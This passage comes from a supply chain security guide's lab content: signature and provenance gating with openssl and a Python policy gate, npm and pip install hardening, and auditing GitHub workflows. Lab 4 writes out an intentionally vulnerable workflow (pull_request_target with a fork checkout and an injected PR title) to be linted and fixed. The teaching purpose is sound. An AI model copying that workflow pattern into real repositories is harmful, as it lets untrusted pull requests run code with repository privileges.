[ "$(shasum -a 256 app.bin | cut -d' ' -f1)" = "$(jq -r '.subject[0].digest.sha256' statement.json)" ] && echo DIGEST-OK || echo DIGEST-MISMATCH`,
        },
        {
          type: 'code',
          lang: 'text',
          caption: 'Real output (OpenSSL 4.1.1, trimmed). Three checks, three outcomes: the real statement verifies, a statement edited after signing fails, and an artifact changed after the statement was written fails the digest match.',
          source: `--- verify the real statement
Signature Verified Successfully
--- forged statement pointing at another digest
C0606C0102000000:error:030000EA:digital envelope routines:EVP_DigestVerify:provider signature failure:...
Signature Verification Failure
exit=1
--- tampered artifact
DIGEST-MISMATCH`,
        },
        {
          type: 'p',
          text: "Now write the gate a deploy pipeline would run. It checks four things in order: the signature verifies, the artifact's digest is a subject of the statement, the predicate type is the one you expect, and the builder and source repository match your policy. Save it as gate.py next to your files and run it three ways: the real artifact, a tampered artifact, and a statement from a different builder that is validly signed by the same key.",
        },
        {
          type: 'code',
          lang: 'python',
          caption: 'gate.py: a minimal policy gate. Note that a valid signature is only the first check; the policy lives in the identity and content checks after it. Run with python3 -I so the interpreter ignores the current directory and environment.',
          source: `import hashlib, json, subprocess, sys

EXPECTED_BUILDER = "https://github.com/acme/platform/.github/workflows/release.yml@refs/heads/main"
EXPECTED_REPO = "https://github.com/acme/app"


def deny(reason: str) -> None:
    print(f"DENY: {reason}")
    sys.exit(1)


def main(artifact: str, statement: str, sig: str, pubkey: str) -> None:
    signature_ok = subprocess.run(
        ["openssl", "pkeyutl", "-verify", "-pubin", "-inkey", pubkey,
         "-rawin", "-in", statement, "-sigfile", sig],
        capture_output=True,
    ).returncode == 0
    if not signature_ok:
        deny("signature does not verify")

    stmt = json.load(open(statement))
    actual = hashlib.sha256(open(artifact, "rb").read()).hexdigest()
    if actual not in [s["digest"]["sha256"] for s in stmt["subject"]]:
        deny("artifact digest is not a subject of the statement")
    if stmt["predicateType"] != "https://slsa.dev/provenance/v1":
        deny("unexpected predicate type")

    pred = stmt["predicate"]
    if pred["runDetails"]["builder"]["id"] != EXPECTED_BUILDER:
        deny("builder is not the trusted release workflow on main")
    if pred["buildDefinition"]["externalParameters"]["repository"] != EXPECTED_REPO:
        deny("source repository is not the expected one")
    print("ALLOW")


main(*sys.argv[1:5])`,
        },
        {
          type: 'code',
          lang: 'bash',
          caption: 'Three runs. The third creates a statement naming a different builder (a fork), signs it with the same key so the signature is genuinely valid, and shows that the identity check is what stops it.',
          source: `echo 'build output v1' > app.bin
python3 -I gate.py app.bin statement.json statement.sig signer.pub

echo 'build output v1 + implant' > bad.bin
python3 -I gate.py bad.bin statement.json statement.sig signer.pub

jq '.predicate.runDetails.builder.id="https://github.com/evil/fork/.github/workflows/release.yml@refs/heads/main"' statement.json > other.json
openssl pkeyutl -sign -inkey signer.key -rawin -in other.json -out other.sig
python3 -I gate.py app.bin other.json other.sig signer.pub`,
        },
        {
          type: 'code',
          lang: 'text',
          caption: 'Real output (Python 3.12, OpenSSL 4.1.1). Allowed, then denied for a digest mismatch, then denied for the wrong builder even though its signature verified. This is the lesson of keyless signing in miniature: the signer identity is the policy.',
          source: `ALLOW
DENY: artifact digest is not a subject of the statement
DENY: builder is not the trusted release workflow on main`,
        },
        {
          type: 'callout',
          tone: 'example',
          title: 'Debug this: a valid signature that protects nothing',
          text: "Suppose a gate only runs the openssl verify and never compares digests. An attacker replaces app.bin with an implant and ships the old statement and signature next to it. The signature verifies, because statement and signature were never touched. What went wrong: the gate checked the signature but not that the statement's subject matches the bytes being deployed. Cosign avoids this by signing the digest itself and verifying by digest; your own gates must do the equivalent. A second hole of the same family is trusting any key: this lab verified against signer.pub, and a real gate must pin which identity may sign.",
        },
        {
          type: 'code',
          lang: 'bash',
          caption: 'The registry version with Cosign, for readers who install it. Not run. Flags are from the Cosign 2.x documentation; confirm with cosign sign --help for your version, which may differ (Cosign 3 changed the default bundle format).',
          source: `# a throwaway local registry
docker run -d --name sc-registry -p 5000:5000 registry:2
# push any small image, then sign by digest with a local key
cosign generate-key-pair
cosign sign --yes --key cosign.key --tlog-upload=false --allow-insecure-registry localhost:5000/app@sha256:<digest>
cosign verify --key cosign.pub --insecure-ignore-tlog localhost:5000/app@sha256:<digest>
# cleanup
docker rm -f sc-registry`,
        },
        {
          type: 'code',
          lang: 'bash',
          caption: 'Cleanup for the openssl version.',
          source: `cd ~ && rm -r ~/sc-lab2`,
        },
      ],
    },
    {
      id: 'lab-3-install-hardening',
      title: 'Lab 3: Install hardening - scripts, lockfile drift and hash mismatches',
      blocks: [
        {
          type: 'callout',
          tone: 'practice',
          title: 'Lab 3 practice card',
          text: "About 25 minutes. Needs Node 20 with npm and Python 3.12 with pip. Run end to end. Only your own local package executes; nothing malicious is downloaded.",
        },
        {
          type: 'p',
          text: "Goal: watch three install-time protections fire: lifecycle scripts blocked, a stale lockfile rejected by `npm ci`, and a wrong hash rejected by pip.",
        },
        {
          type: 'list',
          ordered: true,
          items: [
            "Create the local postinstall package and install it normally, then with --ignore-scripts (commands in the package attacks section).",
            "In a fresh app, run npm install of a package to create a lockfile, then add a dependency to package.json by hand without updating the lockfile.",
            "Run npm ci and read the error.",
            "Create a pip requirements file with a hash (pip section), then corrupt the hash and install in --require-hashes mode.",
            "Remove the hash entirely and read what pip tells you.",
          ],
        },
        {
          type: 'code',
          lang: 'bash',
          caption: 'Steps 2 and 3 (appB already has a lockfile from the earlier install). The node one-liner adds left-pad to package.json only.',
          source: `cd ~/sc-lab3/appB
node -e "const p=require('./package.json');p.dependencies['left-pad']='1.3.0';require('fs').writeFileSync('package.json',JSON.stringify(p,null,2))"
npm ci --ignore-scripts 2>&1 | head -8`,
        },
        {
          type: 'code',
          lang: 'text',
          caption: 'Real output (npm 10.8.2). npm ci refuses because package.json and the lockfile disagree. This is the behaviour you want in CI: drift is an error, not a silent upgrade.',
          source: `npm error code EUSAGE
npm error
npm error \`npm ci\` can only install packages when your package.json and package-lock.json or npm-shrinkwrap.json are in sync. Please update your lock file with \`npm install\` before continuing.
npm error
npm error Missing: left-pad@1.3.0 from lock file`,
        },
        {
          type: 'code',
          lang: 'bash',
          caption: 'Steps 4 and 5. bad.txt changes the first hex digit of the hash; loose.txt has no hash.',
          source: `cd ~/sc-lab3/py
sed 's/--hash=sha256:./--hash=sha256:0/' requirements.txt > bad.txt
python3 -m pip install --dry-run --no-deps --require-hashes -r bad.txt 2>&1 | tail -8

printf 'idna==3.7\\n' > loose.txt
python3 -m pip install --dry-run --no-deps --require-hashes -r loose.txt 2>&1 | tail -3`,
        },
        {
          type: 'code',
          lang: 'text',
          caption: 'Real output (pip 24.3.1, trimmed). The first error shows expected versus actual hash. The second is the more useful one in practice: pip prints the hash the archive actually had, which you can add to your requirements file after you have reviewed the package.',
          source: `ERROR: THESE PACKAGES DO NOT MATCH THE HASHES FROM THE REQUIREMENTS FILE. If you have updated the package versions, please update the hashes. Otherwise, examine the package contents carefully; someone may have tampered with them.
    idna==3.7 from https://files.pythonhosted.org/.../idna-3.7-py3-none-any.whl (from -r bad.txt (line 1)):
        Expected sha256 02fee1fc78add43492d3a1898bfa6d8a904cc97d8427f683ed8e798d07761aa0
             Got        82fee1fc78add43492d3a1898bfa6d8a904cc97d8427f683ed8e798d07761aa0

ERROR: Hashes are required in --require-hashes mode, but they are missing from some requirements. ...
    idna==3.7 --hash=sha256:82fee1fc78add43492d3a1898bfa6d8a904cc97d8427f683ed8e798d07761aa0`,
        },
        {
          type: 'callout',
          tone: 'example',
          title: 'Break it on purpose: switch CI to npm install',
          text: "Change a Dockerfile from npm ci to npm install and add a caret range such as ^4.17.0 to package.json. The build still passes, but the resolved version can now differ between Tuesday and Friday, and the lockfile in the image is not the one you reviewed. Symptom: two builds of the same commit produce different dependency trees. Cause: npm install is allowed to resolve and rewrite the lockfile. Fix: npm ci in CI and in Dockerfiles, and a PR check that fails if package-lock.json changes during the install.",
        },
        {
          type: 'code',
          lang: 'bash',
          caption: 'Cleanup (the marker file was already removed in the lab).',
          source: `cd ~ && rm -r ~/sc-lab3
rm -f ~/.sc-lab3-marker`,
        },
      ],
    },
    {
      id: 'lab-4-audit-workflow',
      title: 'Lab 4: Audit a vulnerable workflow with actionlint',
      blocks: [
        {
          type: 'callout',
          tone: 'practice',
          title: 'Lab 4 practice card',
          text: "About 15 minutes. Needs actionlint (a single Go binary; `brew install actionlint`). Run end to end with actionlint 1.7.12. No GitHub account is needed: the linter reads files only.",
        },
        {
          type: 'p',
          text: "Goal: lint a workflow that mixes the two classic mistakes (privileged trigger plus fork checkout, and an injected expression) and see what a linter does and does not catch. Find the fault yourself first, then compare.",
        },
        {
          type: 'list',
          ordered: true,
          items: [
            "Create the workflow file below in a throwaway directory.",
            "Read it and list every problem you can see before running anything.",
            "Run actionlint on it and compare.",
            "Fix the injection with the env pattern, change the trigger to pull_request, and rerun.",
          ],
        },
        {
          type: 'code',
          lang: 'bash',
          caption: 'The workflow under review and the lint run.',
          source: y(`mkdir -p ~/sc-lab4/.github/workflows && cd ~/sc-lab4
cat > .github/workflows/greet.yml <<'EOF'
name: greet
on:
  pull_request_target:
    types: [opened, edited]
jobs:
  label:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: @{{ github.event.pull_request.head.sha }}
      - name: Log title
        run: echo "Title is @{{ github.event.pull_request.title }}"
EOF
actionlint -no-color .github/workflows/greet.yml; echo "exit=$?"`),
        },
        {
          type: 'code',
          lang: 'text',
          caption: 'Real output (actionlint 1.7.12). It flags the injected title on line 13. It says nothing about the fork checkout under pull_request_target on line 11 or the unpinned checkout@v4: those are policy and trigger-design problems that need a security-focused linter such as zizmor, a review rule, or both.',
          source: `.github/workflows/greet.yml:13:33: "github.event.pull_request.title" is potentially untrusted. avoid using it directly in inline scripts. instead, pass it through an environment variable. [expression]
   |
13 |         run: echo "Title is \${{ github.event.pull_request.title }}"
   |                                 ^~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
exit=1`,
        },
        {
          type: 'p',
          text: "Now fix all four faults, not only the one the linter flagged, and confirm both tools are quiet. The SHA below is an example for actions/checkout; look up the current release SHA from the action's repository rather than copying it.",
        },
        {
          type: 'code',
          lang: 'yaml',
          caption: "The corrected workflow: pull_request trigger, empty top-level permissions with a per-job read grant, the title routed through env, and checkout pinned to a full SHA.",
          source: `name: greet
on: pull_request
permissions: {}
jobs:
  label:
    runs-on: ubuntu-latest
    permissions:
      contents: read
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683
      - name: Log title
        env:
          TITLE: \${{ github.event.pull_request.title }}
        run: echo "Title is $TITLE"`,
        },
        {
          type: 'code',
          lang: 'bash',
          caption: "Rerun the linter and the pin check from the CI hardening section.",
          source: `actionlint -no-color .github/workflows/greet.yml; echo "exit=$?"
python3 -I pin_audit.py .github/workflows; echo "exit=$?"`,
        },
        {
          type: 'code',
          lang: 'text',
          caption: "Real output. actionlint prints nothing when it finds nothing; the pin check reports zero unpinned.",
          source: `exit=0
0 unpinned
exit=0`,
        },
        {
          type: 'callout',
          tone: 'example',
          title: 'What went wrong in this workflow',
          text: "Four faults, one caught by this linter. One: the title is pasted into the script (caught). Two: pull_request_target checks out the fork head, so untrusted code runs with base-repository privileges. Three: no permissions block, so the token falls back to the repository default. Four: checkout@v4 is a mutable tag. Fixing only the one the tool flagged leaves the more dangerous one, which is why linting complements review and an organisation-level allowed-actions policy rather than replacing them.",
        },
        {
          type: 'code',
          lang: 'bash',
          caption: 'Cleanup.',
          source: `cd ~ && rm -r ~/sc-lab4`,
        },
      ],
    },
    {
      id: 'field-troubleshooting',
      title: 'Field troubleshooting',
      blocks: [
        {
          type: 'p',
          text: "Four scenarios that show up in the first months of running these controls. The commands are the first three you would reach for. Outputs are described rather than pasted, since each depends on your cluster and registry.",
        },
        {
          type: 'callout',
          tone: 'example',
          title: 'Scenario 1: every deploy is denied after a Fulcio or Rekor incident',
          text: "Symptom: admission denies pods with a signature verification error and nothing changed in your policy. First commands: `kubectl get events -A --field-selector reason=PolicyViolation | head`, then `cosign verify` with your identity and issuer flags against one denied digest from a laptop, then check the Sigstore status page. If the laptop verifies and the webhook does not, the webhook cannot reach the services (egress, DNS, timeouts). If neither verifies, the services or the trust root are the problem. Root cause is a dependency on public services in the deploy path. Fix: use the pre-approved break-glass exception for the specific digest, then restore. Prevention: monitor webhook error rate, consider a private Sigstore instance, and exercise the break-glass quarterly.",
        },
        {
          type: 'callout',
          tone: 'example',
          title: 'Scenario 2: signed images are admitted but unsigned ones are too',
          text: "Symptom: an unsigned test image started in production. First commands: `kubectl get clusterpolicy require-signed-images -o yaml | grep -n validationFailureAction`, then `kubectl get policyreport -A | grep -i fail`, then look at the pod's image reference. If the action is Audit, the policy only records. If the image is from a registry outside `imageReferences`, no rule matched. Root cause: Audit left on after rollout, or a missing deny-by-default registry allowlist. Fix: Enforce plus an allowlist rule. Prevention: a CI check that fails if production policies are in Audit, and a test that deploys a known-unsigned image and expects a denial.",
        },
        {
          type: 'callout',
          tone: 'example',
          title: 'Scenario 3: the scanner is red on a finding with no fix',
          text: "Symptom: the pipeline fails on a CRITICAL in a base image package and the team cannot fix it. First commands: run the scan with and without `--ignore-unfixed`, run `trivy image --format json | jq` on the finding to read the fixed-version field, then check whether the base image has a newer tag. If fixed-version is empty, the gate should not fail on it. If a fix exists in a newer base, the gate is right. Root cause: the gate lacks `--ignore-unfixed` or the base image was never rebuilt. Fix: rebuild on a schedule and gate on fixable findings; record not-affected cases as VEX. Prevention: track unfixed criticals separately with an owner and an expiry.",
        },
        {
          type: 'callout',
          tone: 'example',
          title: 'Scenario 4: a build suddenly installs a different version',
          text: "Symptom: the same commit built yesterday and today produces different dependency trees, and a test breaks. First commands: `git diff --stat package-lock.json` after the install step, grep the Dockerfile and CI for `npm install` or unpinned `pip install`, then compare the SBOMs of the two images with `diff <(jq -S '.components[].purl' a.json) <(jq -S '.components[].purl' b.json)`. The diff names the package that moved. Root cause: install resolved ranges instead of reading the lockfile, or a base image tag moved. Fix: npm ci, hashes for pip, digest-pinned bases. Prevention: Renovate bumps, and a CI step that fails if the lockfile changes.",
        },
        {
          type: 'code',
          lang: 'bash',
          caption: 'Diff two SBOMs by purl to name the package that moved, and a CI guard that fails the build when an install rewrote the lockfile. The first part was run, with b.json a copy of the Lab 1 SBOM edited to lodash 4.17.21.',
          source: `diff <(jq -S '.components[].purl' a.json) <(jq -S '.components[].purl' b.json)

# CI guard, after the install step
npm ci --ignore-scripts
git diff --exit-code package-lock.json || { echo "lockfile changed during install"; exit 1; }`,
        },
        {
          type: 'code',
          lang: 'text',
          caption: 'Real output of the diff. Only the moved package appears, which is the point of storing an SBOM per build.',
          source: `2c2
< "pkg:npm/lodash@4.17.15"
---
> "pkg:npm/lodash@4.17.21"`,
        },
      ],
    },
    {
      id: 'scope-next-steps',
      title: 'What this guide does not cover, and where to go next',
      blocks: [
        {
          type: 'p',
          text: "Supply chain security is wider than this chapter. It does not teach source-code review practice, build reproducibility in depth (the practice of producing bit-identical outputs so a second builder can check the first), commercial software composition analysis, running your own Sigstore deployment, or language-specific topics such as Go module proxies and Maven checksums. Those are the next steps if one of them is your job. Also note the honest limits: signatures and provenance do not detect a trusted maintainer turned hostile, and no scanner finds a novel implant. Residual risk exists; the stack makes it visible sooner and smaller.",
        },
        {
          type: 'list',
          items: [
            "Read the SLSA v1.0 specification end to end, then the provenance predicate definition, and compare with what your builder emits.",
            "Run Syft, Grype and Cosign yourself (the commands in this guide are from their documentation) against a real image in a throwaway registry.",
            "Read the Sigstore documentation on verification and on running a private instance.",
            "Read two postmortems end to end: the xz-utils backdoor timeline and the tj-actions/changed-files compromise, and write down which control in this guide would have mattered for each.",
          ],
        },
      ],
    },
  ],
  sources: [
    { title: 'SLSA v1.0: levels', url: 'https://slsa.dev/spec/v1.0/levels', note: 'Opened. Confirms Build L1 to L3 (no L4 in v1.0) and the one-line meaning of each level.' },
    { title: 'GitHub Docs: Secure use reference for Actions', url: 'https://docs.github.com/en/actions/reference/security/secure-use', note: 'Opened. Source for SHA pinning, intermediate environment variables against script injection, and least-privilege GITHUB_TOKEN.' },
    { title: 'Sigstore: overview', url: 'https://docs.sigstore.dev/about/overview/', note: 'Opened. Roles of Cosign, Fulcio and Rekor; the page does not state a certificate lifetime.' },
    { title: 'npm CLI: npm ci', url: 'https://docs.npmjs.com/cli/v10/commands/npm-ci', note: 'Opened. npm ci needs an existing lockfile and fails when it disagrees with package.json.' },
    { title: 'pip: secure installs (hash-checking mode)', url: 'https://pip.pypa.io/en/stable/topics/secure-installs/', note: 'Opened. --require-hashes semantics and automatic activation when any requirement has a hash.' },
    { title: 'Kyverno: verify images with Sigstore (keyless)', url: 'https://release-1-18-0.kyverno.io/docs/policy-types/cluster-policy/verify-images/sigstore/', note: 'Opened. Keyless subject and issuer fields, GitHub workflow identities, and the Deprecated heading on ClusterPolicy pages.' },
    { title: 'Trivy 0.54.1 command help (local)', note: 'Run locally: trivy sbom --help confirms --ignore-unfixed, --exit-code and the experimental --vex flag. Lab outputs for SBOM, npm, pip, openssl, actionlint and gate.py are from real local runs on 2026-12-22.' },
  ],
}
